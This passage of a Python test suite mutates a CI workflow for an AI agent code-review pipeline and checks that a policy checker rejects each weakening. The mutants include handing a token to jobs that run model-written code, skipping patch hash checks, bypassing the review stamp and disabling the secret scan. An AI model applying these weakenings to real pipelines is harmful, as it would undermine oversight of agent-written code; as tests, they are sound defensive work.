            self.js(w, job).remove(step(w, job, "parent"))

        def bytes_unchecked(w, job):
            st = step(w, job, "select")
            st["run"] = st["run"].replace('test "$got" = "$WANT"\n', "", 1)

        def bytes_checked_after_apply(w, job):
            js = self.js(w, job)
            st = step(w, job, "select")
            js.remove(st)
            js.insert(js.index(step(w, job, "apply")) + 1, st)

        def another_hash(w, job):
            step(w, job, "select")["env"]["WANT"] = "${{ needs.final-verify-select.outputs.parent }}"

        def another_artifact(w, job):
            dl = next(s for s in self.js(w, job) if str(s.get("uses", "")).startswith("actions/download-artifact@"))
            dl["with"]["name"] = "candidate-c1"

        def unit_ignorable(w, job):
            w["jobs"][job]["continue-on-error"] = True

        def unit_as_a_variable(w, job):
            # The first version: `make gate-unit UNIT=<t>` set UNIT, a make and
            # an env variable, for the target, where `make all` sets none.
            step(w, job, "gate")["run"] = 'make gate-unit UNIT="$TARGET"\n'

        def fail_fast_restored(w, job):
            w["jobs"][job]["strategy"]["fail-fast"] = True

        def units_fixed(w, job):
            w["jobs"][job]["strategy"]["matrix"]["target"] = ["harness", "lint"]

        def a_unit_added(w, job):
            w["jobs"][job]["strategy"]["matrix"]["include"] = [{"target": "e2e"}]

        def a_unit_excluded(w, job):
            w["jobs"][job]["strategy"]["matrix"]["exclude"] = [{"target": "coverage"}]

        def a_service(w, job):
            w["jobs"][job]["services"] = {"db": {"image": "postgres"}}

        every = "job `%(job)s` runs every command gate.yml runs"
        unit = "job `%(job)s` runs its unit after the apply and nothing else"
        matrix = "job `%(job)s` runs one leg per unit final-verify-select listed"
        taken = "job `%(job)s` refuses any bytes but those whose sha256 is"
        self.run_mutants(((with_a_model, "job `%(job)s` runs no model and holds no model credential"),
                          (writes, "job `%(job)s` holds exactly contents: read: no write token"),
                          (harness_dropped, every), (gate_ready_dropped, unit), (target_moved, unit),
                          (target_with_env, unit), (target_fixed, every), (harness_for_every_unit, unit),
                          (target_for_the_harness_too, unit),
                          (pins_in_a_leg, "job `%(job)s` leaves the action pins to final-verify-pins"),
                          (gate_ignorable, "no step in `%(job)s` can fail without failing the gate"),
                          (checkout_script_after_apply,
                           "job `%(job)s` runs nothing from the checkout's .github/ once the candidate is applied"),
                          (a_model_key, "job `%(job)s` references exactly the secrets it may hold"),
                          (gate_unbounded, "job `%(job)s` bounds each gate step on its own"),
                          (harness_too_long, "job `%(job)s` bounds each gate step on its own"),
                          (parent_after_the_apply, "job `%(job)s` checks out the parent it gates on before"),
                          (no_parent, "job `%(job)s` checks out the parent it gates on before"),
                          (bytes_unchecked, taken), (bytes_checked_after_apply, taken), (another_hash, taken),
                          (another_artifact, "job `%(job)s` downloads exactly"),
                          (unit_ignorable, "job `%(job)s` is a leg and nothing more"),
                          (a_service, "job `%(job)s` is a leg and nothing more"),
                          (fail_fast_restored, matrix), (unit_as_a_variable, unit), (units_fixed, matrix), (a_unit_added, matrix),
                          (a_unit_excluded, matrix)),
                         GATE_LEG_JOBS)

    def test_the_pin_check_moved_or_weakened_is_rejected(self):
        """The one step holding the token runs on the parent, where nothing
        model-written ever is: in its own job, never in a leg, and gate.yml's
        command exactly."""
        def pins(w):
            return step(w, "final-verify-pins", "pins")

        def token_in_a_leg(w):
            step(w, "final-verify-gate", "gate")["env"]["GH_TOKEN"] = "${{ secrets.GITHUB_TOKEN }}"

        def token_on_the_test(w):
            step(w, "final-verify-pins", "pins-test")["env"] = {"GH_TOKEN": "${{ secrets.GITHUB_TOKEN }}"}

        def unresolved(w):
            pins(w)["run"] = "bash .github/scripts/verify-action-pins.sh\n"

        def pins_dropped(w):
            self.js(w, "final-verify-pins").remove(pins(w))

        def candidate_downloaded(w):
            self.js(w, "final-verify-pins").insert(1, copy.deepcopy(next(
                s for s in self.js(BASE, "final-verify-gate")
                if str(s.get("uses", "")).startswith("actions/download-artifact@"))))

        def candidate_applied(w):
            self.js(w, "final-verify-pins").append(copy.deepcopy(step(BASE, "final-verify-gate", "apply")))

        def on_the_event_commit(w):
            self.js(w, "final-verify-pins").remove(step(w, "final-verify-pins", "parent"))

        moved = "of the final gate's jobs, only final-verify-pins's pin resolution holds the token"
        runs = "final-verify-pins runs gate.yml's action-pin commands"
        self.cases(((token_in_a_leg, moved), (token_on_the_test, moved), (unresolved, runs), (pins_dropped, runs),
                    (candidate_downloaded, "final-verify-pins downloads and applies nothing"),
                    (candidate_applied, "final-verify-pins downloads and applies nothing"),
                    (on_the_event_commit, runs)))

    def test_a_part_of_the_gate_read_downstream_is_rejected(self):
        """Everything downstream reads a verdict: a later job taking a leg's
        result, or select's choice, would read a gate nobody aggregated."""
        def synthesis_reads_a_leg(w):
            step(w, "synthesis", "decide")["env"]["FV_GATE"] = "${{ needs.final-verify-gate.result }}"

        def publish_reads_select(w):
            w["jobs"]["publish"]["steps"][0].setdefault("env", {})["P"] = (
                "${{ needs.final-verify-select.outputs.parent }}")

        def conflict_resolve_reads_pins(w):
            w["jobs"]["conflict-resolve"]["steps"][0].setdefault("env", {})["P"] = (
                "${{ needs.final-verify-pins.result }}")

        reads = "no job but the final gate's own reads a part of it"
        self.cases(((synthesis_reads_a_leg, reads), (publish_reads_select, reads),
                    (conflict_resolve_reads_pins, reads)))

    def test_the_gate_timeouts_cut_back_are_rejected(self):
        """`make harness` took 20m22s on a GitHub runner (PR #47's gate run),
        so a harness step bounded at 15 timed out the first live run, and a
        leg's budget is sized on its longest unit: each cut is refused."""
        for job, minutes in (("final-verify-gate", 60), ("final-verify-fallback", 45),
                             ("final-verify-conflict-gate", 60)):
            with self.subTest(job=job, minutes=minutes):
                self.assert_fails_with(mutated(lambda w: w["jobs"][job].__setitem__("timeout-minutes", minutes)),
                                       "job `%s` is bounded at" % job)
        for job in GATE_LEG_JOBS:
            with self.subTest(job=job, step="gate-harness"):
                self.assert_fails_with(mutated(lambda w: step(w, job, "gate-harness").__setitem__(
                    "timeout-minutes", 15)), "job `%s` bounds each gate step on its own" % job)

    def test_a_verdict_misread_is_rejected(self):
        """The gate passed only when the pins and every unit succeeded: a unit
        skipped, cancelled or timed out while owed reads failed, a fallback
        that did not run is `none`, and a verdict job that reads anything but
        the run's own results is refused."""
        def verdict(w):
            return step(w, "final-verify", "verdict")

        def skipped_passes(w):
            verdict(w)["run"] = verdict(w)["run"].replace(
                'if [ "$PINS" = success ] && [ "$GATE" = success ]; then gate=passed;',
                'if [ "$PINS" = success ] && [ "$GATE" != failure ]; then gate=passed;', 1)

        def pins_unread(w):
            verdict(w)["run"] = verdict(w)["run"].replace('[ "$PINS" = success ] && ', "", 1)

        def fallback_unrun_passes(w):
            verdict(w)["run"] = verdict(w)["run"].replace("skipped) fallback=none ;;", "skipped) fallback=passed ;;", 1)

        def gate_from_a_file(w):
            verdict(w)["env"]["GATE"] = "${{ steps.x.outputs.gate }}"

        def failure_not_failing(w):
            st = w["jobs"]["final-verify"]["steps"][1]
            st["run"] = st["run"].replace('if [ "$GATE" = failed ]; then', 'if [ "$GATE" = nope ]; then', 1)

        def select_failure_not_failing(w):
            st = w["jobs"]["final-verify"]["steps"][1]
            st["run"] = st["run"].replace('if [ "$SELECT" != success ]; then', 'if false; then', 1)

        def checks_out(w):
            w["jobs"]["final-verify"]["steps"].insert(0, copy.deepcopy(self.js(BASE, "final-verify-gate")[0]))

        def parent_from_a_leg(w):
            w["jobs"]["final-verify"]["outputs"]["parent"] = "${{ steps.verdict.outputs.parent }}"

        is_passed = "final-verify's verdict is `passed` only when the pins and every unit succeeded"
        self.cases(((skipped_passes, is_passed), (pins_unread, is_passed), (fallback_unrun_passes, is_passed),
                    (gate_from_a_file, "final-verify's verdict reads whether select gated"),
                    (failure_not_failing, "final-verify fails when select did not succeed or the gate failed"),
                    (select_failure_not_failing, "final-verify fails when select did not succeed or the gate failed"),
                    (checks_out, "final-verify checks out nothing and runs two steps"),
                    (parent_from_a_leg, "final-verify hands on the parent, the base, the candidate")))

    def test_a_refused_resolution_recorded_as_a_gate_is_rejected(self):
        """A resolution final-verify-conflict's stamp refused is `refused`,
        which the synthesis never chooses — never a `failed` gate it would."""
        def verdict(w):
            return step(w, "final-verify-conflict", "verdict")

        def as_failed(w):
            verdict(w)["run"] = verdict(w)["run"].replace('echo "gate=refused"', 'echo "gate=failed"', 1)

        def pins_unread(w):
            verdict(w)["run"] = verdict(w)["run"].replace('[ "$PINS" = success ] && ', "", 1)

        def unread(w):
            del verdict(w)["env"]["SELECT"]

        def unvouched(w):
            st = step(w, "final-verify-conflict-select", "select")
            st["run"] = st["run"].replace("python3 -I .github/agent-review-stamp vouch", "true", 1)

        def leg_unchecked(w):
            st = step(w, "final-verify-conflict-gate", "select")
            st["env"]["WANT"] = "${{ needs.final-verify-select.outputs.patch_sha256 }}"

        recorded = "job `final-verify-conflict` records a resolution its stamp refused as `refused`"
        self.cases(((as_failed, recorded), (pins_unread, recorded),
                    (unread, "final-verify-conflict reads the stamp's, the pins' and the units' results"),
                    (unvouched, "final-verify-conflict-select vouches for the resolution"),
                    (leg_unchecked, "job `final-verify-conflict-gate` refuses any bytes but those whose sha256 is")))

    def test_final_verify_choosing_off_the_stamp_is_rejected(self):
        """The newest candidate the stamp vouches for, an older one when it
        does not — named in `refused`, never a failed step — gated only when
        it applies and the run finished, and the parent read before anything
        lands."""
        def sel(w):
            return step(w, "final-verify-select", "select")

        def units_first(w):
            js = self.js(w, "final-verify-select")
            st = step(w, "final-verify-select", "units")
            js.remove(st)
            js.insert(js.index(sel(w)), st)

        def applied_in_select(w):
            self.js(w, "final-verify-select").append(copy.deepcopy(step(BASE, "final-verify-gate", "apply")))

        def refusal_fails(w):
            sel(w)["run"] = sel(w)["run"].replace(
                '"$RUNNER_TEMP/cands/candidate-c$n" --base "$BASE_SHA"; then',
                '"$RUNNER_TEMP/cands/candidate-c$n" --base "$BASE_SHA"; then :; else exit 1; fi; if true; then', 1)

        def oldest_first(w):
            sel(w)["run"] = sel(w)["run"].replace("for n in 3 2 1; do", "for n in 1 2 3; do", 1)

        def unvouched(w):
            sel(w)["run"] = sel(w)["run"].replace(
                'if python3 -I .github/agent-review-stamp vouch --dir "$RUNNER_TEMP/cands/candidate-c$n" '
                '--base "$BASE_SHA"; then', "if true; then", 1)

        def refused_unsaid(w):
            sel(w)["run"] = sel(w)["run"].replace('refused="${refused:+$refused,}candidate-c$n"\n', "", 1)

        def a_failed_referees_candidate(w):
            sel(w)["run"] = sel(w)["run"].replace('if [ "${!var}" != success ]; then continue; fi\n', "", 1)

        def a_salvage_gated(w):
            sel(w)["run"] = sel(w)["run"].replace(' && [ "$FINISHED" = true ]', "", 1)

        def a_conflict_gated(w):
            sel(w)["run"] = sel(w)["run"].replace('[ "$conflict" = false ] && ', "", 1)

        def refused_dropped(w):
            del w["jobs"]["final-verify"]["outputs"]["refused"]

        def refused_from_a_file(w):
            w["jobs"]["final-verify"]["outputs"]["refused"] = "${{ steps.verdict.outputs.refused }}"

        def gated_dropped(w):
            del w["jobs"]["final-verify-select"]["outputs"]["gated"]

        def result_from_a_file(w):
            sel(w)["env"]["R3"] = "${{ steps.x.outputs.r3 }}"

        def finished_from_a_file(w):
            sel(w)["env"]["FINISHED"] = "true"

        newest = "final-verify-select gates the newest candidate a successful referee uploaded and the stamp vouches"
        self.run_mutants(((units_first, "final-verify-select lists the units last"),
                          (applied_in_select, "final-verify-select applies nothing to its working tree"),
                          (refusal_fails, newest), (oldest_first, newest), (unvouched, newest),
                          (refused_unsaid, newest), (a_failed_referees_candidate, newest),
                          (a_salvage_gated, newest), (a_conflict_gated, newest),
                          (refused_dropped, "final-verify hands on the parent, the base, the candidate"),
                          (refused_from_a_file, "final-verify hands on the parent, the base, the candidate"),
                          (gated_dropped, "final-verify-select outputs the parent, the base, the candidate"),
                          (result_from_a_file, "final-verify-select's select reads each referee's result"),
                          (finished_from_a_file, "final-verify-select's select reads each referee's result")))

    def test_select_decision_rewritten_before_its_outputs_is_rejected(self):
        """The decision lines were checked by membership on a downstream-project, so a
        later `gated=false` (the gate skipped, read as `skipped`, the pull
        request ready and ungated), `gated=true` or `chosen_sha=$implementer_sha`
        inserted before the output block passed. They are one run of lines
        ending the step."""
        def before_outputs(line):
            def mutate(w):
                st = step(w, "final-verify-select", "select")
                st["run"] = st["run"].replace("{\n  echo \"parent=$parent\"", line + "\n{\n  echo \"parent=$parent\"", 1)
                assert line in st["run"], "the anchor moved"
            mutate.__name__ = "before_outputs_" + line.split("=")[0]
            return mutate

        def output_block_not_last(w):
            st = step(w, "final-verify-select", "select")
            st["run"] = st["run"] + 'echo "gated=false" >> "$GITHUB_OUTPUT"\n'

        run = "final-verify-select's decision — gated, the two sha256, the output block — is one run of lines"
        self.cases(((before_outputs("gated=false"), run), (before_outputs("gated=true"), run),
                    (before_outputs("chosen_sha=$implementer_sha"), run), (output_block_not_last, run)))

    def test_units_off_anything_but_the_parents_makefile_are_rejected(self):
        """The units are `make gate-targets` on the parent: every target `make
        all` runs, the harness first, a name that is not a plain target
        refused — and the skeleton's `make all` and `make gate-targets` read
        one PARALLEL."""
        def units(w):
            return step(w, "final-verify-select", "units")

        read_file = 'units=$(bash .github/agent-gate-units < "$RUNNER_TEMP/gate-targets")'
        listing = 'make -s gate-targets SKELETON_GATE_OUT="$RUNNER_TEMP/gate-targets"\n' + read_file

        def swap(w, old, new):
            assert old in units(w)["run"], "the anchor moved"
            units(w)["run"] = units(w)["run"].replace(old, new, 1)

        def own_rule(w):
            swap(w, read_file, "units=$(awk 'BEGIN{printf \"[\\\"harness\\\"\"} "
                               "{printf \",\\\"%s\\\"\", $0} END{print \"]\"}' \"$RUNNER_TEMP/gate-targets\")")

        def a_target_dropped(w):
            swap(w, read_file, 'units=$(grep -vx iac "$RUNNER_TEMP/gate-targets" | bash .github/agent-gate-units)')

        def make_at_the_head_of_a_pipe(w):
            # The first version: under a run step's bash, with no pipefail, a
            # `make gate-targets` that failed left what it printed to be gated.
            swap(w, listing, "units=$(make -s gate-targets | bash .github/agent-gate-units)")

        def units_off_stdout(w):
            # The second: the list read off make's stdout, where a project
            # Makefile's parse-time `$(info …)` joins it.
            swap(w, listing, "targets=$(make -s --no-print-directory gate-targets)\n"
                             "units=$(printf '%s\\n' \"$targets\" | bash .github/agent-gate-units)")

        def harness_only(w):
            units(w)["run"] = units(w)["run"].replace(
                'echo "units=$units"', "echo 'units=[\"harness\"]'", 1)

        def off_the_event_commit(w):
            units(w)["env"]["MAIN"] = "${{ github.sha }}"

        listed = "final-verify-select lists `harness` then every target `make gate-targets` names"
        one = "final-verify-select and route's readiness list the units with the one agent-gate-units"
        self.cases(((own_rule, listed), (own_rule, one), (a_target_dropped, listed), (a_target_dropped, one),
                    (harness_only, listed), (units_off_stdout, listed),
                    (make_at_the_head_of_a_pipe, "final-verify-select's units step fails when `make gate-targets` "
                                                 "fails, under a run step's bash with no pipefail"),
                    (off_the_event_commit, "final-verify-select lists the units last, off the parent select read")))

    def test_gate_targets_not_what_make_all_runs_is_rejected(self):
        mk = ROOT / "skeleton.mk"
        text = READ_TEXT(mk)
        targets = "`make gate-targets` lists exactly the PARALLEL"
        unit = "`make gate-unit` runs its one target through the recursive $(MAKE) `all` runs"
        seen = "a leg's unit step hands its target what `make all` would"
        listed = "\t@printf '%s\\n' $(PARALLEL) $(if $(SKELETON_GATE_OUT),> '$(SKELETON_GATE_OUT)')\n"
        unit_run = "\t@SKELETON_IN_GATE=1 $(MAKE) $(OUTPUT_SYNC) -j$(JOBS) $(SKELETON_GATE_UNIT)\n"
        for old, new, want in (
                (listed, listed.replace("$(PARALLEL)", "$(filter-out iac,$(PARALLEL))"), targets),
                # The list on stdout beside whatever the Makefile printed.
                (listed, "\t@printf '%s\\n' $(PARALLEL)\n", targets),
                ("\t@SKELETON_IN_GATE=1 $(MAKE) $(OUTPUT_SYNC) -j$(JOBS) $(PARALLEL)\n",
                 "\t@SKELETON_IN_GATE=1 $(MAKE) $(OUTPUT_SYNC) -j$(JOBS) $(PARALLEL) e2e\n", targets),
                (unit_run, "\t@SKELETON_IN_GATE=1 $(MAKE) $(OUTPUT_SYNC) -j $(SKELETON_GATE_UNIT)\n", unit),
                (unit_run, "\t@SKELETON_IN_GATE=1 $(MAKE) -j$(JOBS) $(SKELETON_GATE_UNIT)\n", unit),
                ("\t@SKELETON_IN_GATE=1 $(MAKE) $(OUTPUT_SYNC) -j$(JOBS) $(PARALLEL)\n", "\t@SKELETON_IN_GATE=1 $(MAKE) -j$(JOBS) $(PARALLEL)\n", unit),
                # The unit handed on to the target, as an exported variable
                # or on the sub-make's command line, where `all` sets neither.
                ("\nunexport SKELETON_GATE_UNIT\n", "\nexport SKELETON_GATE_UNIT\n", seen),
                (unit_run, "\t@SKELETON_IN_GATE=1 $(MAKE) $(OUTPUT_SYNC) -j$(JOBS) $(SKELETON_GATE_UNIT) "
                           "SKELETON_GATE_UNIT=$(SKELETON_GATE_UNIT)\n", seen),
                # The unit run at the top level, not through $(MAKE): one
                # MAKELEVEL below what `all` gives its targets.
                (unit_run, "\t@true\n", seen),
                # The re-entry sentinel handed on to the targets' recipes.
                ("\nunexport SKELETON_IN_GATE\n", "\nexport SKELETON_IN_GATE\n", seen)):
            with self.subTest(edit=new.strip()):
                self.assertIn(old, text)
                fixtures = {mk: text.replace(old, new, 1)}

                def read_text(path, *args, **kwargs):
                    return fixtures[path] if path in fixtures else READ_TEXT(path, *args, **kwargs)

                output = io.StringIO()
                with patch.object(Path, "read_text", read_text), \
                        patch.object(sys, "argv", [str(SUITE), str(ROOT)]), contextlib.redirect_stdout(output):
                    try:
                        exec(CHECKER, {"__name__": "__main__"})
                    except SystemExit as exc:
                        status = exc.code
                fails = [ln for ln in output.getvalue().splitlines() if "FAIL" in ln]
                self.assertNotEqual(status, 0)
                self.assertTrue(any(want in ln for ln in fails), fails)

    def test_final_verify_select_run_vouches_newest_first_and_names_the_refused(self):
        """The checked-in select step, run with a stand-in git and stamp: a
        candidate the stamp refuses is passed over and named, an older one
        gated, and the step exits 0 — then the allow case, every candidate
        vouched, gates the newest and refuses nothing."""
        sel = step(BASE, "final-verify-select", "select")
        for vouched, results, want, refused in (
                ("candidate-c1", ("success", "success", "success"), "candidate-c1", "candidate-c3,candidate-c2"),
                ("candidate-c1 candidate-c2 candidate-c3", ("success", "success", "success"), "candidate-c3", ""),
                ("", ("success", "failure", "skipped"), "agent-patch", "candidate-c1")):
            with self.subTest(vouched=vouched, results=results), tempfile.TemporaryDirectory() as tmp:
                t = Path(tmp)
                (t / "bin").mkdir()
                (t / "bin/git").write_text('#!/bin/sh\n[ "$1" = rev-parse ] && echo %s\nexit 0\n' % ("a" * 40))
                (t / "bin/python3").write_text('#!/bin/sh\ncase " $VOUCHED " in *" $(basename "$5") "*) exit 0 ;; '
                                               'esac\nexit 1\n')
                # coreutils' sha256sum on a runner; shasum answers alike where it is absent.
                (t / "bin/sha256sum").write_text('#!/bin/sh\nfor s in /usr/bin/sha256sum /bin/sha256sum; do '
                                                 '[ -x "$s" ] && exec "$s" "$@"; done\nexec shasum -a 256 "$@"\n')
                for f in ("git", "python3", "sha256sum"):
                    (t / "bin" / f).chmod(0o755)
                for c in ("agent-patch", "candidate-c1", "candidate-c2", "candidate-c3"):
                    (t / "rt/cands" / c).mkdir(parents=True)
                    (t / "rt/cands" / c / "agent.patch").write_text(c + "\n")
                env = {"PATH": str(t / "bin") + os.pathsep + os.defpath, "RUNNER_TEMP": str(t / "rt"),
                       "GITHUB_OUTPUT": str(t / "out"), "BASE_SHA": "b" * 40, "DEFAULT_BRANCH": "main",
                       "FINISHED": "true", "VOUCHED": vouched, "R1": results[0], "R2": results[1],
                       "R3": results[2]}
                result = run_bash(sel["run"], tmp, env)
                self.assertEqual(result.returncode, 0, result.stderr)
                out = dict(ln.split("=", 1) for ln in (t / "out").read_text().splitlines())
                self.assertEqual((out["candidate"], out["refused"], out["gated"]), (want, refused, "true"))
                self.assertEqual(out["patch_sha256"], hashlib.sha256((want + "\n").encode()).hexdigest())
                self.assertEqual((t / "rt/aside/chosen.patch").read_text(), want + "\n")

    # --- the classifiers ------------------------------------------------------
    def test_a_classifier_weakened_is_rejected(self):
        def cycle_step(w, job):
            return step(w, job, "classify")

        def no_cap(w, job):
            st = cycle_step(w, job)
            st["run"] = re.sub(r' --max "\$MAX"', "", st["run"], count=1)

        def cap_from_elsewhere(w, job):
            cycle_step(w, job)["env"]["MAX"] = "3"

        def other_script(w, job):
            st = cycle_step(w, job)
            st["run"] = st["run"].replace("-I .github/agent-review-cycle", "-I .github/agent-review-cycle.py", 1)

        def other_classes(w, job):
            st = cycle_step(w, job)
            st["run"] = st["run"].replace("--classes .github/agent-review-classes", "--classes .agent/classes", 1)

        def other_cycle(w, job):
            st = cycle_step(w, job)
            st["run"] = re.sub(r"--cycle \S+ --max", "--cycle 9 --max", st["run"], count=1)

        def own_token(w, job):
            cycle_step(w, job).setdefault("env", {})["GH_TOKEN"] = "${{ secrets.GITHUB_TOKEN }}"

        def extra_upload(w, job):
            up = copy.deepcopy(next(s for s in self.js(w, job)
                                    if str(s.get("uses", "")).startswith("actions/upload-artifact@")))
            up["with"]["name"] = "agent-review"
            self.js(w, job).append(up)

        def with_a_model(w, job):
            self.js(w, job).append(self.claude_copy())

        copy_line = 'cp "$RUNNER_TEMP/cycle.out" "$RUNNER_TEMP/delta/verdict.txt"\n'

        def no_verdict(w, job):
            st = cycle_step(w, job)
            self.assertIn(copy_line, st["run"])
            st["run"] = st["run"].replace(copy_line, "", 1)

        def verdict_before_contract(w, job):
            st = cycle_step(w, job)
            st["run"] = st["run"].replace(copy_line, "", 1).replace(
                'case "$next:$reason" in', copy_line.strip() + '\ncase "$next:$reason" in', 1)

        def uploaded_before_verdict(w, job):
            js = self.js(w, job)
            up = next(s for s in js if str(s.get("uses", "")).startswith("actions/upload-artifact@"))
            js.remove(up)
            js.insert(js.index(cycle_step(w, job)), up)

        def no_carry(w, job):
            st = cycle_step(w, job)
            st["run"] = st["run"].replace(' --carry-out "$RUNNER_TEMP/delta/carried.json"', "", 1)

        def contract_widened(w, job):
            st = cycle_step(w, job)
            st["run"] = st["run"].replace("true:delta_rereview|", "true:*|", 1)

        decides = "job `%(job)s` decides the next cycle by the tested script alone"
        self.run_mutants(((no_carry, decides), (no_cap, decides), (cap_from_elsewhere, decides),
                          (other_script, decides), (other_classes, decides), (other_cycle, decides),
                          (contract_widened, decides),
                          (no_verdict, "job `%(job)s` puts its whole verdict in the delta"),
                          (verdict_before_contract, "job `%(job)s` puts its whole verdict in the delta"),
                          (uploaded_before_verdict, "job `%(job)s` puts its whole verdict in the delta"),
                          (own_token, "job `%(job)s` holds exactly contents: read and references no secret"),
                          (extra_upload, "job `%(job)s` uploads the delta it measured"),
                          (with_a_model, "job `%(job)s` runs no model")),
                         CLASSIFY_JOBS)

    def test_a_later_cycle_not_handed_what_was_carried_forward_is_rejected(self):
        carried_line = 'findings+=(--findings "$RUNNER_TEMP/in/carried/carried.json")\n'

        def no_carried_findings(w):
            st = step(w, "classify-c2", "classify")
            self.assertIn(carried_line, st["run"])
            st["run"] = st["run"].replace(carried_line, "", 1)

        def no_carried_download(w):
            js = self.js(w, "classify-c2")
            for s in [s for s in js if (s.get("with") or {}).get("name") == "delta-c1"]:
                js.remove(s)

        def carried_download_conditional(w):
            st = next(s for s in self.js(w, "classify-c2") if (s.get("with") or {}).get("name") == "delta-c1")
            st["if"] = "needs.referee-c1.result == 'success'"

        self.run_mutants(((no_carried_findings, "job `classify-c2` decides the next cycle by the tested script alone"),
                          (no_carried_download, "job `classify-c2` is handed what the previous cycle carried forward"),
                          (carried_download_conditional,
                           "job `classify-c2` is handed what the previous cycle carried forward")))

        def referee_without_carry(w, job):
            st = step(w, job, "prepare")
            self.assertIn(' --carried "$RUNNER_TEMP/in/delta/carried.json"', st["run"])
            st["run"] = st["run"].replace(' --carried "$RUNNER_TEMP/in/delta/carried.json"', "", 1)

        self.run_mutants(((referee_without_carry, "job `%(job)s` hands its referee what the previous cycle carried"),),
                         ("referee-c2", "referee-c3"))

        def referee_c1_with_carry(w):
            st = step(w, "referee-c1", "prepare")
            st["run"] = st["run"].replace(" --out-md", ' --carried "$RUNNER_TEMP/in/delta/carried.json" --out-md', 1)

        self.run_mutants(((referee_c1_with_carry, "job `referee-c1` hands its referee no carry"),))

    # --- the synthesis: token-less, scanned, the one comment ----------------
    def test_the_synthesis_weakened_is_rejected(self):
        def syn(w):
            return self.js(w, "synthesis")

        def scan_steps(w):
            return [s for s in syn(w) if self.KEY_SHAPE in str(s.get("run", ""))]

        def upload(w):
            return next(s for s in syn(w) if str(s.get("uses", "")).startswith("actions/upload-artifact@"))

        def writer(w):
            return next(s for s in syn(w) if ".github/agent-review-synthesis" in str(s.get("run", "")))

        def own_token(w):
            next(s for s in syn(w) if "run" in s).setdefault("env", {})["GH_TOKEN"] = "${{ secrets.GITHUB_TOKEN }}"

        def pull_requests_write(w):
            w["jobs"]["synthesis"]["permissions"] = {"contents": "read", "pull-requests": "write"}

        def no_scan(w):
            for s in scan_steps(w):
                s["run"] = s["run"].replace(self.KEY_SHAPE, "shape=never")

        def scan_after_upload(w):
            js = syn(w)
            for s in scan_steps(w):
                js.remove(s)
                js.append(s)

        def scan_ignorable(w):
            for s in scan_steps(w):
                s["continue-on-error"] = True

        def posts_itself(w):
            syn(w).append({"name": "mutant", "run": 'gh pr comment 1 --body-file "$RUNNER_TEMP/x.md"\n'})

        def with_a_model(w):
            syn(w).append(self.claude_copy())

        def results_from_a_file(w):
            raw = yaml.safe_dump(w["jobs"]["synthesis"]["steps"]).replace("needs.referee-c1.result",
                                                                          "steps.read.outputs.r")
            w["jobs"]["synthesis"]["steps"] = yaml.safe_load(raw)

        def two_uploads(w):
            syn(w).append(copy.deepcopy(upload(w)))

        def verdict_hardwired(w):
            w["jobs"]["synthesis"]["outputs"]["degraded"] = "false"

        def decision_elsewhere(w):
            w["jobs"]["synthesis"]["outputs"]["parent"] = "${{ github.sha }}"

        def what_ran_from_the_configuration(w):
            w["jobs"]["synthesis"]["outputs"]["refereed"] = "${{ needs.route.outputs.cycles }}"

        def what_ran_dropped(w):
            del w["jobs"]["synthesis"]["outputs"]["gated"]

        def unknown_script(w):
            st = step(w, "synthesis", "decide")
            st["run"] = st["run"].replace(".github/agent-review-decide", ".agent/decide", 1)

        def no_degraded_flag(w):
            st = writer(w)
            st["run"] = re.sub(r' --degraded "\$DEGRADED"', "", st["run"], count=1)

        def no_published_flag(w):
            st = writer(w)
            st["run"] = st["run"].replace(' --artifact "$ARTIFACT"', "", 1)

        def gate_of_the_first_candidate_only(w):
            # The resolution's gate dropped: a failed conflict gate would
            # publish with no "Gate failed" in the comment.
            writer(w)["env"]["GATE"] = "${{ needs.final-verify.outputs.gate }}"

        def unverified_dropped(w):
            st = writer(w)
            st["run"] = st["run"].replace(' --unverified "$UNVERIFIED"', "", 1)

        def unverified_hardwired(w):
            writer(w)["env"]["UNVERIFIED"] = ""

        def reasons_elsewhere(w):
            st = writer(w)
            st["run"] = st["run"].replace('--draft-reasons "$RUNNER_TEMP/draft-reasons.txt"',
                                          '--draft-reasons "$RUNNER_TEMP/other.txt"', 1)

        def refused_unheard(w):
            del step(w, "synthesis", "decide")["env"]["FV_REFUSED"]

        def refused_from_elsewhere(w):
            step(w, "synthesis", "decide")["env"]["FV_REFUSED"] = ""

        def a_result_unheard(w):
            del step(w, "synthesis", "decide")["env"]["R_REFEREE_C2"]

        def decide_ignorable(w):
            step(w, "synthesis", "decide")["continue-on-error"] = True

        self.run_mutants(((unverified_dropped, "job `synthesis` runs the synthesis once, with exactly"),
                          (unverified_hardwired, "job `synthesis` tells the synthesis what is published"),
                          (reasons_elsewhere, "job `synthesis` tells the synthesis what is published"),
                          (own_token, "job `synthesis` holds exactly contents: read and references no secret"),
                          (pull_requests_write, "job `synthesis` holds exactly contents: read"),
                          (no_scan, "job `synthesis` scans what it wrote for a key shape"),
                          (scan_after_upload, "job `synthesis` scans what it wrote for a key shape"),
                          (scan_ignorable, "job `synthesis` scans what it wrote for a key shape"),
                          (posts_itself, "job `synthesis` runs only the tested scripts and the shell's own words"),
                          (with_a_model, "job `synthesis` runs no model"),
                          (results_from_a_file, "job `synthesis` records each loop job's result from `needs`"),
                          (two_uploads, "before its one upload"),
                          (verdict_hardwired, "job `synthesis` hands on the candidate, the parent, the degraded"),
                          (decision_elsewhere, "job `synthesis` hands on the candidate, the parent, the degraded"),
                          (what_ran_from_the_configuration, "what ran — reviewers, refereed, gated"),
                          (what_ran_dropped, "what ran — reviewers, refereed, gated"),
                          (unknown_script, "job `synthesis` runs python3 only as one of its tested scripts"),
                          (no_degraded_flag, "job `synthesis` runs the synthesis once, with exactly"),
                          (no_published_flag, "job `synthesis` runs the synthesis once, with exactly"),
                          (gate_of_the_first_candidate_only, "job `synthesis` tells the synthesis what is published"),
                          (refused_unheard, "the refused candidates included, as FV_REFUSED"),
                          (refused_from_elsewhere, "the refused candidates included, as FV_REFUSED"),
                          (a_result_unheard, "the refused candidates included, as FV_REFUSED"),
                          (decide_ignorable, "from the one step that runs agent-review-decide")))

    # --- effort, turns and timeouts -----------------------------------------
    def test_effort_per_role_moved_or_dropped_is_rejected(self):
        """Sonnet implements at high, every Opus review, referee and conflict
        resolution runs at xhigh, the orchestrator states none (a downstream-project
        decision of 2026-10-03); its two sub-agents state theirs."""
        def effort(job, old, new):
            def mutate(w):
                st = claude_step(w, job)
                self.assertIn(old, st["with"]["claude_args"])
                st["with"]["claude_args"] = st["with"]["claude_args"].replace(old, new, 1)
            mutate.__name__ = "%s %r -> %r" % (job, old, new)
            return mutate

        agent_effort = "--effort ${{ needs.route.outputs.implementer_effort }}"
